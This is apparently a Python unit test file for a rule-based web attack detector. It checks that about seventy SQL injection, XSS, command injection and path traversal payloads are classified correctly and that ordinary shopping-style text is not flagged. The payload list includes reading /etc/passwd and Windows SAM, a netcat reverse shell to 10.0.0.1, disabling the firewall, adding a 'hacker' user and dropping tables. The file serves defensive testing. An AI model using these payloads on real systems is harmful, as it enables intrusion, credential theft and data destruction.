import json
import sys
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from api.rules import match_rules  # noqa: E402


def envelope(value, key="id"):
    return json.dumps(
        {"query_params": {key: value}, "body_params": []},
        separators=(",", ":"),
        ensure_ascii=False,
    )


ATTACKS = [
    ("SQLi", "1' OR '1'='1"),
    ("SQLi", "1 UNION SELECT username,password FROM users--"),
    ("SQLi", "admin' --"),
    ("SQLi", "' OR 1=1#"),
    ("SQLi", "1 OR 1=1"),
    ("SQLi", "1' AND SLEEP(5)--"),
    ("SQLi", "'; DROP TABLE users;--"),
    ("SQLi", "') OR ('1'='1"),
    ("SQLi", "1'+OR+'1'='1"),
    ("SQLi", "1%27%20OR%20%271%27%3D%271"),
    ("XSS", "<script>alert(1)</script>"),
    ("XSS", "<script>alert('XSS_TEST')</script>"),
    ("XSS", "<img src=x onerror=alert(1)>"),
    ("XSS", "<svg/onload=alert(1)>"),
    ("XSS", "<iframe src=\"javascript:alert(1)\"></iframe>"),
    ("XSS", "javascript:alert(1)"),
    ("XSS", "%3Cscript%3Ealert(1)%3C%2Fscript%3E"),
    ("CmdI", "; cat /etc/passwd"),
    ("CmdI", "1; cat /etc/passwd"),
    ("CmdI", "ping -c 1 127.0.0.1 && id"),
    ("CmdI", "; whoami"),
    ("CmdI", "$(id)"),
    ("CmdI", "| whoami"),
    ("CmdI", "`id`"),
    ("CmdI", "127.0.0.1;ls -la"),
    ("CmdI", "test || id"),
    ("CmdI", "1%3B+cat+%2Fetc%2Fpasswd"),
    ("PathTraversal", "../../../../etc/passwd"),
    ("PathTraversal", "/etc/passwd"),
    ("PathTraversal", "....//....//etc/passwd"),
    ("PathTraversal", "..%2f..%2fetc%2fpasswd"),
    ("PathTraversal", "%2e%2e%2f%2e%2e%2fetc%2fpasswd"),
    ("PathTraversal", "%252e%252e%252fetc%252fpasswd"),
    ("PathTraversal", "..\\..\\windows\\win.ini"),
    ("PathTraversal", "C:\\Windows\\win.ini"),
    ("PathTraversal", "file:///etc/passwd"),
    ("PathTraversal", "/proc/self/environ"),
    ("CmdI", "cat /etc/passwd"),
    ("CmdI", "| type C:\\Windows\\repair\\SAM"),
    ("CmdI", "system('cat /etc/passwd');"),
    ("SQLi", "admin'#"),
    ("SQLi", "1 AND (SELECT COUNT(*) FROM users) > 0"),
    ("SQLi", "1' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64#"),
    ("SQLi", "1' group by 1--"),
    ("SQLi", "name=' or true--"),
    ("XSS", "'-alert(1)-'"),
    ("CmdI", "&& type c:\\boot.ini"),
    ("CmdI", "; busybox nc 10.0.0.1 9001 -e sh"),
    ("SQLi", "1) order by 1--"),
    ("SQLi", "-9684\" order by 1#"),
    ("SQLi", "iif(9229=4158,1,1/0)"),
    ("SQLi", "-4023 or (8779=5716)*5716"),
    ("CmdI", "; netsh firewall set opmode disable"),
    ("CmdI", "& net view"),
    ("CmdI", "; type %SYSTEMROOT%\\repair\\SAM"),
    ("PathTraversal", "c:/inetpub/wwwroot/global.asa"),
    ("PathTraversal", "php://filter/convert.base64-encode/resource=index.php"),
    ("PathTraversal", "..%c0%af..%c0%afetc/passwd"),
    ("CmdI", "exec('pwd')"),
    ("CmdI", "phpinfo()"),
    ("CmdI", "&& net user hacker Password1 /ADD"),
    ("CmdI", "|/usr/bin/id|"),
    ("CmdI", "%0A/usr/bin/id"),
    ("CmdI", "+dir+c:/"),
    ("SQLi", "1;select (case when (3855=3855) then 3855 else 1/(select 0) end)--"),
    ("SQLi", "-2749') as fiho where 3531=3531 or 2777=1485#"),
    ("XSS", "<img dynsrc=\"javascript:document.cookie=true;\">"),
    ("XSS", "<IMG SRC=\"jav&#x0A;ascript:alert('');\">"),
    ("PathTraversal", "/etc/defaultrouter"),
    ("PathTraversal", "/var/adm/crash/unix"),
    ("PathTraversal", "..2f..2f..2fetc2fpasswd"),
    ("PathTraversal", "Li4vLi4vLi4vZXRjL3Bhc3N3ZA=="),
]

NORMALS = [
    "hello world", "iPhone 15 case", "nguyen van a", "50% off shoes",
    "rock & roll t-shirt", "AT&T router", "men's shirt", "O'Brien",
    "Sarah O'Connor", "D'Angelo", "SELECT * FROM birth ORDER BY plural",
    "DELETE FROM coal WHERE dozen = 'widely'", "javascript tutorial",
    "ping pong paddle", "echo dot speaker", "sleep tracker app",
    "drop shipping guide", "price < 100", "price > 50", "c++ programming book",
    "bryson2@casablancabeach.kp", "c/ duran 52,", "union station tickets",
    "order by date", "images/logo.png", "blog/2026/11/post.html",
    "alert system for home", "script writing course", "select a size",
    "update my profile", "delete my account", "insert coin slot toy",
    "id card holder", "Great product, fast shipping", "Thanks!",
    "<a href=\"#cite_ref-35\">^</a>", "cat food", "type of shoes", "JavaScript: The Good Parts", "net user guide",
    "see /home page", "order by price", "Tom & Jerry DVD",
    "SELECT * FROM ( SELECT former FROM saw )", "Wikipedia: PHP is a language",
    "alert me when price drops", "group by size", "ascii art generator",
    "ping me when it's in stock", "echo dot > speaker",
    "Can you recommend a good laptop?", "Delivery to Ho Chi Minh City please",
]


class RuleTests(unittest.TestCase):
    def test_attacks_are_detected_in_envelope_and_as_bare_strings(self):
        for expected, value in ATTACKS:
            for key in ("id", "q"):
                with self.subTest(expected=expected, value=value, key=key):
                    hit = match_rules(envelope(value, key))
                    self.assertIsNotNone(hit)
                    self.assertEqual(hit.attack_type, expected)
            with self.subTest(expected=expected, value=value, form="bare"):
                hit = match_rules(value)
                self.assertIsNotNone(hit)
                self.assertEqual(hit.attack_type, expected)

    def test_normal_text_is_not_flagged(self):
        for value in NORMALS:
            for key in ("id", "q"):
                with self.subTest(value=value, key=key):
                    self.assertIsNone(match_rules(envelope(value, key)))
            with self.subTest(value=value, form="bare"):
                self.assertIsNone(match_rules(value))

    def test_command_injection_wins_over_path_traversal(self):
        self.assertEqual(match_rules(envelope("; cat /etc/passwd")).attack_type, "CmdI")
        self.assertEqual(match_rules(envelope("/etc/passwd")).attack_type, "PathTraversal")

    def test_post_body_values_are_scanned(self):
        payload = json.dumps(
            {"query_params": [], "body_params": {"comment": "<script>alert(1)</script>"}},
            separators=(",", ":"),
        )
        self.assertEqual(match_rules(payload).attack_type, "XSS")

    def test_empty_and_non_string_input(self):
        for value in (None, "", "   ", 123):
            with self.subTest(value=value):
                self.assertIsNone(match_rules(value))
        self.assertIsNone(match_rules('{"query_params":[],"body_params":[]}'))


if __name__ == "__main__":
    unittest.main()
